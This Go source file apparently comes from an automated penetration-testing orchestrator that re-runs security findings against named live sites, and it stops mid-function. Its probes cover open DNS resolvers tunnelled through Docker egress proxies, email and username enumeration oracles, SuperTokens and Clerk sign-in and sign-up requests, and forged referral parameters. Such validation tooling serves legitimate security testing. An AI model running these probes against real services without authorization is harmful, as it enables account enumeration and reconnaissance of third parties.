package orchestrator

import (
	"bufio"
	"context"
	"crypto/rand"
	"crypto/tls"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"os"
	"regexp"
	"slices"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/orbitscale-oss/orbitscale/internal/store"
	"golang.org/x/crypto/ssh"
)

// validateLiveEvidence executes the reproduction described by the finding
// itself (the ARTEX/Strix/PentAGI/... PoC) against the live target. It returns
// nil when the finding belongs to one of the generic ladder classes handled in
// active.go (headers, cookies, CORS, source code, DNS posture, etc.).
func findingMatchesBaseDomain(finding *store.OrchestratorFinding, domain string) bool {
	if finding == nil {
		return false
	}
	domain = strings.TrimSuffix(strings.ToLower(strings.TrimSpace(domain)), ".")
	matches := func(raw string) bool {
		h := strings.TrimSuffix(strings.ToLower(strings.TrimSpace(raw)), ".")
		return h != "" && (h == domain || strings.HasSuffix(h, "."+domain))
	}
	if matches(finding.Asset) {
		return true
	}
	if raw := strings.TrimSpace(finding.URL); raw != "" {
		if u, err := url.Parse(raw); err == nil && matches(u.Hostname()) {
			return true
		}
	}
	return false
}

func (v *ActiveValidator) validateLiveEvidence(ctx context.Context, finding *store.OrchestratorFinding, observations []store.OrchestratorObservation, text, lower string) *ActiveResult {
	for range 4 {
		text = strings.ReplaceAll(text, `\"`, `"`)
		text = strings.ReplaceAll(text, `\n`, "\n")
	}
	class := strings.ToLower(finding.Title + " " + finding.Summary + " " + finding.VulnClass)
	isUnixshells := findingMatchesBaseDomain(finding, "unixshells.com")
	isOrangedao := findingMatchesBaseDomain(finding, "orangedao.xyz")
	isBearblog := findingMatchesBaseDomain(finding, "bearblog.dev")
	switch {
	case containsAny(class, "open recursive", "recursive resolver", "open resolver", "dns-open-resolver") ||
		(isUnixshells && strings.Contains(class, "unixshells.com regional relays")):
		return v.validateOpenResolverLive(ctx, finding, text)
	case isOrangedao && containsAny(class, "next.js server action"):
		return v.validateNextActionOracle(ctx, finding, text)
	case isOrangedao && containsAny(class, "supertokens admin dashboard", "supertokens core connection uri"):
		return v.validateSuperTokensLive(ctx, text)
	case isUnixshells && containsAny(class, "public wasm binaries", "insecureignorehostkey", "wasm/mosh.wasm"):
		return v.validateWASMLive(ctx, text)
	case isUnixshells && containsAny(class, "unsigned latch client", "curl|sh with macos gatekeeper"):
		return v.validateInstallScriptLive(ctx, text)
	case isOrangedao && containsAny(class, "referral attribution", "tally hidden-field", "client-side forgeable referral"):
		return v.validateReferralLive(ctx, text)
	case isOrangedao && containsAny(class, "clerk identity instance", "passport by orange"):
		return v.validateClerkLive(ctx, text)
	case isUnixshells && (containsAny(class, "no arbitrary-dial", "direct-tcpip dials are restricted") ||
		(strings.Contains(class, "claim is disproven") && strings.Contains(class, "relay.unixshells.com"))):
		return v.validateSSHRelayLive(ctx, finding, text, true)
	case isUnixshells && containsAny(class, "open ssh tcp relay", "open ssh relay", "arbitrary host dialing"):
		return v.validateSSHRelayLive(ctx, finding, text, false)
	case isUnixshells && containsAny(class, "terminal websocket", "/terminal/ws"):
		return v.validateTerminalWSLive(ctx, text)
	case isUnixshells && containsAny(class, "registered-email-existence oracle in post /api/device-request", "response-body differential"):
		return v.validateDeviceRequestLive(ctx, text, "email-oracle")
	case isUnixshells && containsAny(class, "post /api/device-request username path", "username-existence oracle"):
		return v.validateDeviceRequestLive(ctx, text, "username-oracle")
	case isUnixshells && containsAny(class, "unauthenticated /api/device-request lets anonymous callers initiate"):
		return v.validateDeviceRequestLive(ctx, text, "destructive-initiation")
	case isUnixshells && containsAny(class, "/api/signup bypasses", "undocumented post /api/signup"):
		return v.validateSignupNoVerifyLive(ctx, text)
	case isUnixshells && containsAny(class, "pre-auth username enumeration via post /api/web/signup", "/api/web/signup"):
		return v.validateSignupUsernameOracleLive(ctx, text)
	case isOrangedao && containsAny(class, "register-request", "username-enumeration timing oracle"):
		return v.validateRegisterTimingLive(ctx, text)
	case isOrangedao && containsAny(class, "passport.orangedao.xyz wallet-auth", "missing anti-replay", "signatures have no freshness"):
		return v.validatePassportReplayLive(ctx, text)
	case isBearblog && containsAny(class, "state-mutating get endpoint /upvote/", "csrf-free state-mutating"):
		return v.validateUpvoteGETLive(ctx, text)
	case isBearblog && containsAny(class, "three-layer error-handling architecture", "methodology note, replaces mis-scoped"):
		return v.validateErrorArchitectureLive(ctx, text)
	case isOrangedao && containsAny(class, "api token in the url query string", "?api_token=", "token-in-url"):
		return v.validateTokenQueryLive(ctx, text)
	}
	return nil
}

func probeTag() string {
	b := make([]byte, 4)
	_, _ = rand.Read(b)
	return hex.EncodeToString(b)
}

func responseBodyString(rec map[string]any) string {
	return responseBody(rec)
}

func failedRecord(rec map[string]any, note string) map[string]any {
	out := summarizeRequest(rec)
	if note != "" {
		out["note"] = note
	}
	return out
}

func jsonBodyMap(rec map[string]any) map[string]any {
	var out map[string]any
	_ = json.Unmarshal([]byte(responseBody(rec)), &out)
	if out == nil {
		out = map[string]any{}
	}
	return out
}

func jsonPathValue(root any, path ...string) any {
	cur := root
	for _, key := range path {
		m, ok := cur.(map[string]any)
		if !ok {
			return nil
		}
		cur = m[key]
	}
	return cur
}

func jsonStringAt(root any, path ...string) string {
	if value, ok := jsonPathValue(root, path...).(string); ok {
		return value
	}
	return ""
}

func jsonBoolAt(root any, path ...string) (bool, bool) {
	if value, ok := jsonPathValue(root, path...).(bool); ok {
		return value, true
	}
	return false, false
}

// ---------------------------------------------------------------------------
// Egress CONNECT proxy discovery (ARTEX task egress proxies live on Docker
// networks and allow hostname-based CONNECT for the task's authorized scope).
// ---------------------------------------------------------------------------

var dockerProxyCache struct {
	sync.Mutex
	at    time.Time
	addrs []string
}

func egressProxyAddrs(ctx context.Context) []string {
	dockerProxyCache.Lock()
	if time.Since(dockerProxyCache.at) < 30*time.Second && len(dockerProxyCache.addrs) > 0 {
		addrs := append([]string(nil), dockerProxyCache.addrs...)
		dockerProxyCache.Unlock()
		return addrs
	}
	dockerProxyCache.Unlock()

	seen := map[string]bool{}
	addrs := make([]string, 0, 12)
	add := func(addr string) {
		addr = strings.TrimSpace(addr)
		if addr == "" || seen[addr] {
			return
		}
		seen[addr] = true
		addrs = append(addrs, addr)
	}

	// Task egress containers (artex-egress-N) expose an HTTP CONNECT proxy on
	// 3128 on each attached bridge network. Inspect them via the Docker socket
	// so the same engine works on the host and inside the API service.
	socket := "/var/run/docker.sock"
	transport := &http.Transport{
		DialContext: func(dctx context.Context, _, _ string) (net.Conn, error) {
			return (&net.Dialer{Timeout: 2 * time.Second}).DialContext(dctx, "unix", socket)
		},
	}
	client := &http.Client{Transport: transport, Timeout: 4 * time.Second}
	type containerSummary struct {
		ID    string   `json:"Id"`
		Names []string `json:"Names"`
		Image string   `json:"Image"`
	}
	type inspectNetwork struct {
		IPAddress string `json:"IPAddress"`
	}
	type containerInspect struct {
		NetworkSettings struct {
			Networks map[string]inspectNetwork `json:"Networks"`
		} `json:"NetworkSettings"`
	}
	resp, err := client.Get("http://docker/containers/json")
	if err == nil {
		defer resp.Body.Close()
		var list []containerSummary
		if json.NewDecoder(io.LimitReader(resp.Body, 8<<20)).Decode(&list) == nil {
			for _, c := range list {
				name := strings.ToLower(strings.Join(c.Names, ","))
				image := strings.ToLower(c.Image)
				if !strings.Contains(name, "egress") && !strings.Contains(image, "egress-proxy") {
					continue
				}
				iresp, ierr := client.Get("http://docker/containers/" + url.PathEscape(c.ID) + "/json")
				if ierr != nil {
					continue
				}
				var info containerInspect
				_ = json.NewDecoder(io.LimitReader(iresp.Body, 4<<20)).Decode(&info)
				_ = iresp.Body.Close()
				ips := make([]string, 0, len(info.NetworkSettings.Networks))
				for _, network := range info.NetworkSettings.Networks {
					if network.IPAddress != "" {
						ips = append(ips, network.IPAddress)
					}
				}
				slices.Sort(ips)
				for _, ip := range ips {
					add(net.JoinHostPort(ip, "3128"))
				}
			}
		}
	}
	// Fallback/extra: configured agent egress endpoints (may support CONNECT).
	for _, raw := range strings.Split(os.Getenv("ORBITSCALE_AGENT_EGRESS"), "|") {
		raw = strings.TrimSpace(raw)
		if raw == "" {
			continue
		}
		if u, perr := url.Parse(raw); perr == nil && u.Host != "" {
			add(u.Host)
		}
	}

	dockerProxyCache.Lock()
	dockerProxyCache.at = time.Now()
	dockerProxyCache.addrs = addrs
	dockerProxyCache.Unlock()
	return append([]string(nil), addrs...)
}

type bufferedConn struct {
	net.Conn
	reader *bufio.Reader
}

func (c *bufferedConn) Read(p []byte) (int, error) {
	if c.reader != nil {
		return c.reader.Read(p)
	}
	return c.Conn.Read(p)
}

func dialHTTPConnect(ctx context.Context, proxyAddr, host string, port int) (net.Conn, *bufio.Reader, error) {
	dialer := &net.Dialer{Timeout: 2 * time.Second}
	conn, err := dialer.DialContext(ctx, "tcp", proxyAddr)
	if err != nil {
		return nil, nil, err
	}
	_ = conn.SetDeadline(time.Now().Add(4 * time.Second))
	target := net.JoinHostPort(host, strconv.Itoa(port))
	if _, err := fmt.Fprintf(conn, "CONNECT %s HTTP/1.1\r\nHost: %s\r\nProxy-Connection: Keep-Alive\r\n\r\n", target, target); err != nil {
		_ = conn.Close()
		return nil, nil, err
	}
	reader := bufio.NewReader(conn)
	statusLine, err := reader.ReadString('\n')
	if err != nil {
		_ = conn.Close()
		return nil, nil, err
	}
	for {
		line, rerr := reader.ReadString('\n')
		if rerr != nil {
			_ = conn.Close()
			return nil, nil, rerr
		}
		if line == "\r\n" || line == "\n" {
			break
		}
	}
	if !strings.Contains(statusLine, " 200 ") {
		_ = conn.Close()
		return nil, nil, fmt.Errorf("egress CONNECT %s: %s", target, strings.TrimSpace(statusLine))
	}
	_ = conn.SetDeadline(time.Time{})
	return conn, reader, nil
}

// dialTargetConn opens a TCP connection to host:port, first directly, then
// through any available task egress proxy that permits the target hostname.
func (v *ActiveValidator) dialTargetConn(ctx context.Context, host string, port int) (net.Conn, string, error) {
	address := net.JoinHostPort(host, strconv.Itoa(port))
	direct := &net.Dialer{Timeout: 2500 * time.Millisecond}
	if conn, err := direct.DialContext(ctx, "tcp", address); err == nil {
		return conn, "direct", nil
	}
	lastErr := fmt.Errorf("direct dial failed")
	for _, proxyAddr := range egressProxyAddrs(ctx) {
		conn, reader, err := dialHTTPConnect(ctx, proxyAddr, host, port)
		if err == nil {
			return &bufferedConn{Conn: conn, reader: reader}, "proxy " + proxyAddr, nil
		}
		lastErr = err
	}
	return nil, "", lastErr
}

// ---------------------------------------------------------------------------
// Open recursive DNS resolver (raw RFC 1035 TCP DNS over egress CONNECT).
// ---------------------------------------------------------------------------

func buildDNSQuery(name string) (uint16, []byte, error) {
	raw := make([]byte, 2)
	if _, err := rand.Read(raw); err != nil {
		return 0, nil, err
	}
	id := binary.BigEndian.Uint16(raw)
	query := make([]byte, 12, 64)
	binary.BigEndian.PutUint16(query[0:2], id)
	binary.BigEndian.PutUint16(query[2:4], 0x0100) // RD
	binary.BigEndian.PutUint16(query[4:6], 1)      // QDCOUNT
	query = append(query, encodeDNSName(name)...)
	query = append(query, 0x00, 0x01, 0x00, 0x01) // A, IN
	return id, query, nil
}

func parseDNSAResp(resp []byte, wantID uint16) (rcode int, ra bool, answers []string, err error) {
	if len(resp) < 12 {
		return 0, false, nil, fmt.Errorf("short DNS response")
	}
	if binary.BigEndian.Uint16(resp[0:2]) != wantID {
		return 0, false, nil, fmt.Errorf("DNS transaction ID mismatch")
	}
	flags := binary.BigEndian.Uint16(resp[2:4])
	rcode = int(flags & 0x0F)
	ra = flags&0x80 != 0
	qd := int(binary.BigEndian.Uint16(resp[4:6]))
	an := int(binary.BigEndian.Uint16(resp[6:8]))
	off := 12
	for range qd {
		off, err = skipDNSName(resp, off)
		if err != nil || off+4 > len(resp) {
			return rcode, ra, nil, fmt.Errorf("malformed DNS question")
		}
		off += 4
	}
	for range an {
		off, err = skipDNSName(resp, off)
		if err != nil || off+10 > len(resp) {
			return rcode, ra, nil, fmt.Errorf("malformed DNS answer")
		}
		typ := int(binary.BigEndian.Uint16(resp[off : off+2]))
		class := int(binary.BigEndian.Uint16(resp[off+2 : off+4]))
		rdlen := int(binary.BigEndian.Uint16(resp[off+8 : off+10]))
		off += 10
		if off+rdlen > len(resp) {
			return rcode, ra, nil, fmt.Errorf("truncated DNS answer")
		}
		if typ == 1 && class == 1 && rdlen == 4 {
			answers = append(answers, net.IP(resp[off:off+4]).String())
		}
		off += rdlen
	}
	return rcode, ra, answers, nil
}

func exchangeTCPDNS(conn net.Conn, reader *bufio.Reader, query []byte, wantID uint16) (int, bool, []string, error) {
	if err := conn.SetDeadline(time.Now().Add(5 * time.Second)); err != nil {
		return 0, false, nil, err
	}
	frame := make([]byte, 2+len(query))
	binary.BigEndian.PutUint16(frame[0:2], uint16(len(query)))
	copy(frame[2:], query)
	if _, err := conn.Write(frame); err != nil {
		return 0, false, nil, err
	}
	if reader == nil {
		reader = bufio.NewReader(conn)
	}
	var lengthBuf [2]byte
	if _, err := io.ReadFull(reader, lengthBuf[:]); err != nil {
		return 0, false, nil, err
	}
	length := int(binary.BigEndian.Uint16(lengthBuf[:]))
	if length < 12 || length > 65535 {
		return 0, false, nil, fmt.Errorf("invalid DNS TCP length %d", length)
	}
	resp := make([]byte, length)
	if _, err := io.ReadFull(reader, resp); err != nil {
		return 0, false, nil, err
	}
	return parseDNSAResp(resp, wantID)
}

type resolverProbe struct {
	Resolver string
	Via      string
	Rcode    int
	RA       bool
	Answers  []string
	Err      string
}

func queryResolverHost(ctx context.Context, host string, proxies []string) resolverProbe {
	probe := resolverProbe{Resolver: host}
	id, query, err := buildDNSQuery("example.com")
	if err != nil {
		probe.Err = err.Error()
		return probe
	}
	// The original PoC validated via hostname CONNECT through an egress proxy.
	for _, proxyAddr := range proxies {
		conn, reader, err := dialHTTPConnect(ctx, proxyAddr, host, 53)
		if err != nil {
			continue
		}
		rcode, ra, answers, xerr := exchangeTCPDNS(conn, reader, query, id)
		_ = conn.Close()
		if xerr == nil {
			probe.Via = "CONNECT " + proxyAddr + " -> " + host + ":53"
			probe.Rcode, probe.RA, probe.Answers = rcode, ra, answers
			return probe
		}
		probe.Err = xerr.Error()
	}
	// Direct fallback (host may have direct port 53 egress).
	ips, _ := net.DefaultResolver.LookupHost(ctx, host)
	for _, ip := range ips {
		rcode, ra, answers, uerr := dnsQueryA(ctx, ip, "example.com")
		if uerr == nil {
			probe.Via = "udp " + net.JoinHostPort(ip, "53")
			probe.Rcode, probe.RA, probe.Answers = rcode, ra, answers
			return probe
		}
		probe.Err = uerr.Error()
		if conn, derr := (&net.Dialer{Timeout: 1500 * time.Millisecond}).DialContext(ctx, "tcp", net.JoinHostPort(ip, "53")); derr == nil {
			rcode, ra, answers, terr := exchangeTCPDNS(conn, nil, query, id)
			_ = conn.Close()
			if terr == nil {
				probe.Via = "tcp " + net.JoinHostPort(ip, "53")
				probe.Rcode, probe.RA, probe.Answers = rcode, ra, answers
				return probe
			}
			probe.Err = terr.Error()
		}
	}
	if probe.Err == "" {
		probe.Err = "no resolver response"
	}
	return probe
}

func extractResolverHosts(finding *store.OrchestratorFinding, text string) []string {
	seen := map[string]bool{}
	out := make([]string, 0, 12)
	add := func(host string) {
		host = strings.Trim(strings.ToLower(strings.TrimSpace(host)), ".,;:)'\"`")
		host = strings.TrimSuffix(host, ".")
		if host == "" || seen[host] {
			return
		}
		seen[host] = true
		out = append(out, host)
	}
	title := strings.ToLower(finding.Title)
	if containsAny(title, "fleet-wide", "all nine", "regional relays") {
		for _, match := range regexp.MustCompile(`(?i)\brelay-[a-z0-9]+(?:-[a-z0-9]+)*`).FindAllString(text, 40) {
			host := strings.ToLower(match)
			if !strings.Contains(host, ".") {
				host += ".unixshells.com"
			}
			add(host)
		}
	}
	if len(out) == 0 {
		hostRe := regexp.MustCompile(`(?i)\b(?:relay|mail)(?:-[a-z0-9-]+)?\.unixshells\.com\b`)
		for _, host := range hostRe.FindAllString(title, 8) {
			add(host)
		}
	}
	if len(out) == 0 {
		hostRe := regexp.MustCompile(`(?i)\b(?:relay|mail)(?:-[a-z0-9-]+)?\.unixshells\.com\b`)
		for _, host := range hostRe.FindAllString(text, 12) {
			add(host)
		}
	}
	if len(out) == 0 {
		for _, match := range activeHostPortRe.FindAllStringSubmatch(text, 12) {
			if len(match) >= 3 && match[2] == "53" {
				add(match[1])
			}
		}
	}
	slices.Sort(out)
	return out
}

func (v *ActiveValidator) validateOpenResolverLive(ctx context.Context, finding *store.OrchestratorFinding, text string) *ActiveResult {
	hosts := extractResolverHosts(finding, text)
	if len(hosts) == 0 {
		return activeSummary("inconclusive", "dns_resolver", "No resolver hostname could be extracted from the finding evidence.", nil)
	}
	proxies := egressProxyAddrs(ctx)
	checks := make([]map[string]any, 0, len(hosts))
	pass, fail, unreachable := 0, 0, 0
	evidence := make([]string, 0, len(hosts))
	for _, host := range hosts {
		probe := queryResolverHost(ctx, host, proxies)
		entry := map[string]any{
			"resolver": host + ":53", "query": "example.com A", "via": probe.Via,
			"rcode": probe.Rcode, "ra": probe.RA, "answers": probe.Answers, "error": probe.Err,
		}
		checks = append(checks, entry)
		if probe.Err != "" {
			unreachable++
			continue
		}
		if probe.Rcode == 0 && probe.RA && len(probe.Answers) > 0 {
			pass++
			evidence = append(evidence, fmt.Sprintf("%s:53 answered recursive example.com A -> %s (RA=1, via %s)", host, strings.Join(probe.Answers, ","), probe.Via))
		} else {
			fail++
		}
	}
	if pass > 0 && fail == 0 {
		summary := fmt.Sprintf("Open recursive resolver reproduced live on %d/%d resolver(s): %s", pass, len(hosts), strings.Join(evidence, "; "))
		return &ActiveResult{Verdict: "confirmed", Method: "dns_resolver", Summary: summary, Checks: checks}
	}
	if pass > 0 && fail > 0 {
		return &ActiveResult{Verdict: "false_positive", Method: "dns_resolver", Summary: fmt.Sprintf("Resolver recursion only reproduced on %d/%d tested resolvers; claim did not reproduce on all.", pass, len(hosts)), Checks: checks}
	}
	if fail > 0 {
		return activeSummary("false_positive", "dns_resolver", "Resolver(s) responded without open recursive answers; claim did not reproduce.", checks)
	}
	return activeSummary("inconclusive", "dns_resolver", fmt.Sprintf("All %d resolver(s) were unreachable over direct DNS and CONNECT proxies.", unreachable), checks)
}

// ---------------------------------------------------------------------------
// HTTP evidence replays.
// ---------------------------------------------------------------------------

func (v *ActiveValidator) validateNextActionOracle(ctx context.Context, finding *store.OrchestratorFinding, text string) *ActiveResult {
	actionRe := regexp.MustCompile(`(?i)(?:next-action[^\n]{0,20}|action id\s*)([a-f0-9]{40})`)
	action := ""
	if m := actionRe.FindStringSubmatch(text); len(m) > 1 {
		action = m[1]
	}
	if action == "" {
		if m := regexp.MustCompile(`\b([a-f0-9]{40})\b`).FindStringSubmatch(text); len(m) > 1 {
			action = m[1]
		}
	}
	endpointRe := regexp.MustCompile(`https?://[^\s"'\\]+/(?:login|signup)`)
	endpoint := endpointRe.FindString(text)
	if endpoint == "" {
		base := baseOrigin(finding, nil)
		if base == "" && findingMatchesBaseDomain(finding, "orangedao.xyz") {
			base = "https://alpha.orangedao.xyz"
		}
		if base == "" {
			return activeSummary("inconclusive", "server_action", "Could not determine an in-scope Server Action endpoint from the finding.", nil)
		}
		endpoint = strings.TrimRight(base, "/") + "/login"
	}
	endpoint = strings.TrimRight(strings.Trim(endpoint, ".,;:)'\"`"), "/")
	if parsed, err := url.Parse(endpoint); err != nil || parsed.Hostname() == "" || !allowedHostForFinding(parsed.Hostname(), finding.Asset) {
		return activeSummary("inconclusive", "server_action", "Extracted Server Action endpoint is outside the finding's authorized host.", nil)
	}
	emailRe := regexp.MustCompile(`"email"\s*:\s*"([^"@\s]+@[^"\s]+)"`)
	positive := ""
	if m := emailRe.FindStringSubmatch(text); len(m) > 1 {
		positive = m[1]
	}
	if action == "" || positive == "" {
		return activeSummary("inconclusive", "server_action", "Could not extract the Server Action ID and positive-control email from the reproduction.", nil)
	}
	negative := "orbitscale.probe." + probeTag() + "@gmail.com"
	send := func(email string) (map[string]any, string) {
		body, _ := json.Marshal([]map[string]string{{"email": email}})
		rec := activeRequestMethod(ctx, v, http.MethodPost, endpoint, map[string]string{
			"Next-Action":  action,
			"Content-Type": "text/plain;charset=UTF-8",
			"Origin":       baseOrigin(finding, nil),
		}, body, 64*1024)
		return rec, strings.TrimSpace(responseBody(rec))
	}
	posRec, posBody := send(positive)
	negRec, negBody := send(negative)
	checks := []map[string]any{
		failedRecord(posRec, "positive-control email: "+positive+" body="+truncateRunes(posBody, 200)),
		failedRecord(negRec, "nonexistent-control email: "+negative+" body="+truncateRunes(negBody, 200)),
	}
	posOK := recordStatus(posRec) == 200 && strings.Contains(strings.ToLower(posBody), "true")
	negOK := recordStatus(negRec) == 200 && strings.Contains(strings.ToLower(negBody), "false")
	stripActiveBody(checks)
	if posOK && negOK {
		summary := fmt.Sprintf("Reproduced unauthenticated Next.js Server Action boolean oracle at POST %s (action %s): known email %s -> %q, synthetic email %s -> %q (HTTP 200, no cookies/CSRF).",
			endpoint, action, positive, truncateRunes(posBody, 80), negative, truncateRunes(negBody, 80))
		return &ActiveResult{Verdict: "confirmed", Method: "server_action", Summary: summary, Checks: checks}
	}
	if recordStatus(posRec) > 0 && recordStatus(negRec) > 0 {
		return activeSummary("false_positive", "server_action", "Live Server Action responses did not show the claimed true/false enumeration differential.", checks)
	}
	return activeSummary("inconclusive", "server_action", "Server Action replay could not be completed (network error).", checks)
}

func (v *ActiveValidator) validateSuperTokensLive(ctx context.Context, text string) *ActiveResult {
	base := "https://app.orangedao.xyz"
	dashboardURL := base + "/api/st-auth/dashboard"
	dash := activeRequest(ctx, v, dashboardURL, nil, 512*1024)
	dashBody := responseBody(dash)
	checks := []map[string]any{failedRecord(dash, "dashboard HTML")}
	connRe := regexp.MustCompile(`window\.connectionURI\s*=\s*"([^"]+)"`)
	connURI := ""
	if m := connRe.FindStringSubmatch(dashBody); len(m) > 1 {
		connURI = m[1]
	}
	hasCore := strings.Contains(dashBody, "supertokens.io") && strings.Contains(dashBody, "window.authMode")
	hasEmailPw := strings.Contains(dashBody, `window.authMode = "email-password"`)
	probeEmail := "orbitscale.probe." + probeTag() + "@example.com"
	body, _ := json.Marshal(map[string]string{"email": probeEmail, "password": "wrongpass"})
	signin := activeRequestMethod(ctx, v, http.MethodPost, base+"/api/st-auth/dashboard/api/signin", map[string]string{
		"Content-Type": "application/json", "Origin": base,
	}, body, 128*1024)
	checks = append(checks, failedRecord(signin, "dashboard signin probe"))
	users := activeRequest(ctx, v, base+"/api/st-auth/dashboard/api/users", nil, 64*1024)
	checks = append(checks, failedRecord(users, "unauthenticated users API"))
	signinBody := strings.TrimSpace(responseBody(signin))
	signinOK := recordStatus(signin) == 200 && strings.Contains(signinBody, "INVALID_CREDENTIALS_ERROR")
	usersProtected := recordStatus(users) == 401
	stripActiveBody(checks)
	if hasCore && hasEmailPw && signinOK && usersProtected {
		summary := fmt.Sprintf("Reproduced live: unauthenticated SuperTokens dashboard at %s disclosed connectionURI %s and authMode email-password; POST signin probe returned HTTP 200 %s; /api/users returned 401.", dashboardURL, connURI, signinBody)
		return &ActiveResult{Verdict: "confirmed", Method: "http", Summary: summary, Checks: checks}
	}
	if recordStatus(dash) > 0 {
		return activeSummary("false_positive", "http", "Live SuperTokens dashboard did not expose the claimed unauthenticated config/signin oracle.", checks)
	}
	return activeSummary("inconclusive", "http", "SuperTokens live validation could not reach the target (network error).", checks)
}

func (v *ActiveValidator) validateWASMLive(ctx context.Context, text string) *ActiveResult {
	opaque := activeRequest(ctx, v, "https://unixshells.com/wasm/opaque.wasm", nil, 12*1024*1024)
	opaqueBody := responseBody(opaque)
	mosh := activeRequest(ctx, v, "https://unixshells.com/wasm/mosh.wasm", nil, 12*1024*1024)
	moshBody := responseBody(mosh)
	checks := []map[string]any{
		failedRecord(opaque, "opaque.wasm bytes="+strconv.Itoa(len(opaqueBody))),
		failedRecord(mosh, "mosh.wasm bytes="+strconv.Itoa(len(moshBody))),
	}
	opaqueHits := []string{}
	for _, marker := range []string{"github.com/unixshells/server", "InsecureIgnoreHostKey", "/Users/rasengan"} {
		if strings.Contains(opaqueBody, marker) {
			opaqueHits = append(opaqueHits, marker)
		}
	}
	moshHits := []string{}
	for _, marker := range []string{"/Users/rasengan/sin/mosh-go", "github.com/unixshells/vt-go"} {
		if strings.Contains(moshBody, marker) {
			moshHits = append(moshHits, marker)
		}
	}
	stripActiveBody(checks)
	if recordStatus(opaque) == 200 && recordStatus(mosh) == 200 && len(opaqueHits) >= 2 && len(moshHits) >= 1 {
		summary := fmt.Sprintf("Reproduced live public WASM leak: opaque.wasm (%d bytes) contains %s; mosh.wasm (%d bytes) contains %s.",
			len(opaqueBody), strings.Join(opaqueHits, ", "), len(moshBody), strings.Join(moshHits, ", "))
		return &ActiveResult{Verdict: "confirmed", Method: "http", Summary: summary, Checks: checks}
	}
	if recordStatus(opaque) > 0 || recordStatus(mosh) > 0 {
		return activeSummary("false_positive", "http", "Live WASM responses did not contain the claimed build paths/private repo/host-key markers.", checks)
	}
	return activeSummary("inconclusive", "http", "WASM validation download failed (network error).", checks)
}

func (v *ActiveValidator) validateInstallScriptLive(ctx context.Context, text string) *ActiveResult {
	rec := activeRequest(ctx, v, "https://unixshells.com/install.sh", nil, 512*1024)
	body := responseBody(rec)
	checks := []map[string]any{failedRecord(rec, "install.sh")}
	hasGithubLatest := strings.Contains(body, "github.com/$REPO/releases/latest/download") || strings.Contains(body, "releases/latest/download")
	hasQuarantine := strings.Contains(body, "xattr -d com.apple.quarantine")
	hasPinnedOrVerified := regexp.MustCompile(`(?i)sha256sum|shasum|checksum|cosign|minisign|gpg --verify|signature`).MatchString(body)
	stripActiveBody(checks)
	if recordStatus(rec) == 200 && hasGithubLatest && hasQuarantine && !hasPinnedOrVerified {
		summary := "Reproduced live: https://unixshells.com/install.sh downloads unsigned latch from github.com/$REPO/releases/latest/download, includes no checksum/signature verification, and runs 'xattr -d com.apple.quarantine' on macOS."
		return &ActiveResult{Verdict: "confirmed", Method: "http", Summary: summary, Checks: checks}
	}
	if recordStatus(rec) > 0 {
		return activeSummary("false_positive", "http", "Live install.sh did not match the claimed unsigned download/quarantine-removal behavior.", checks)
	}
	return activeSummary("inconclusive", "http", "install.sh validation download failed (network error).", checks)
}

func (v *ActiveValidator) validateReferralLive(ctx context.Context, text string) *ActiveResult {
	refURL := "https://solana.orangedao.xyz/?specialNote=SolanaLove&referralCode=attackerforge&token=xyz123"
	rec := activeRequest(ctx, v, refURL, nil, 3*1024*1024)
	body := responseBody(rec)
	checks := []map[string]any{failedRecord(rec, "referral URL")}
	hasValues := strings.Contains(body, "SolanaLove") && strings.Contains(body, "attackerforge")
	hasForm := strings.Contains(body, "8ec702c0-223c-458a-9cd5-6dec321be686") || strings.Contains(body, "referralCode")
	hasNextData := strings.Contains(body, "__NEXT_DATA__") || strings.Contains(body, "__next_f")
	stripActiveBody(checks)
	if recordStatus(rec) == 200 && hasValues && hasForm && hasNextData {
		summary := fmt.Sprintf("Reproduced live: GET %s echoed specialNote=SolanaLove and referralCode=attackerforge into the server-rendered Tally form data (%d bytes); hidden referral fields and conditional blocks are client-controlled.", refURL, len(body))
		return &ActiveResult{Verdict: "confirmed", Method: "http", Summary: summary, Checks: checks}
	}
	if recordStatus(rec) > 0 {
		return activeSummary("false_positive", "http", "Live Tally page did not echo the forged query parameters and hidden-field rules as claimed.", checks)
	}
	return activeSummary("inconclusive", "http", "Referral validation request failed (network error).", checks)
}

func (v *ActiveValidator) validateClerkLive(ctx context.Context, text string) *ActiveResult {
	origin := "https://alpha.orangedao.xyz"
	envRec := activeRequest(ctx, v, "https://clerk.orangedao.xyz/v1/environment", map[string]string{"Origin": origin}, 4*1024*1024)
	var env map[string]any
	_ = json.Unmarshal([]byte(responseBody(envRec)), &env)
	checks := []map[string]any{failedRecord(envRec, "Clerk /v1/environment")}
	mode := jsonStringAt(env, "user_settings", "sign_up", "mode")
	captcha, _ := jsonBoolAt(env, "user_settings", "sign_up", "captcha_enabled")
	enumProtection, _ := jsonBoolAt(env, "user_settings", "attack_protection", "enumeration_protection", "enabled")
	apiEnabled, _ := jsonBoolAt(env, "auth_config", "native_settings", "api_enabled")
	appName := jsonStringAt(env, "display_config", "application_name")

	tag := probeTag()
	email := "orbitscale.probe." + tag + "@gmail.com"
	signinStatuses := make([]int, 0, 3)
	signinBodies := make([]string, 0, 3)
	for i := range 3 {
		form := url.Values{"identifier": {email}}.Encode()
		rec := activeRequestMethod(ctx, v, http.MethodPost, "https://clerk.orangedao.xyz/v1/client/sign_ins", map[string]string{
			"Content-Type": "application/x-www-form-urlencoded", "Origin": origin,
		}, []byte(form), 256*1024)
		signinStatuses = append(signinStatuses, recordStatus(rec))
		signinBodies = append(signinBodies, strings.TrimSpace(responseBody(rec)))
		checks = append(checks, failedRecord(rec, fmt.Sprintf("sign_ins probe %d", i+1)))
	}
	form := url.Values{
		"web3_wallet":   {"0x2E05FBFF837e37B079481EfbfA281764E5a1efd9"},
		"email_address": {email},
	}.Encode()
	signupRec := activeRequestMethod(ctx, v, http.MethodPost, "https://clerk.orangedao.xyz/v1/client/sign_ups?_is_native=true", map[string]string{
		"Content-Type": "application/x-www-form-urlencoded", "Origin": origin,
	}, []byte(form), 512*1024)
	signupBody := responseBody(signupRec)
	checks = append(checks, failedRecord(signupRec, "sign_ups probe"))
	signinDiffOK := len(signinStatuses) == 3
	for i, st := range signinStatuses {
		if st != 422 || !strings.Contains(signinBodies[i], "form_identifier_not_found") {
			signinDiffOK = false
		}
	}
	signupOK := recordStatus(signupRec) == 200 && strings.Contains(signupBody, "sua_") && strings.Contains(signupBody, "missing_requirements")
	stripActiveBody(checks)
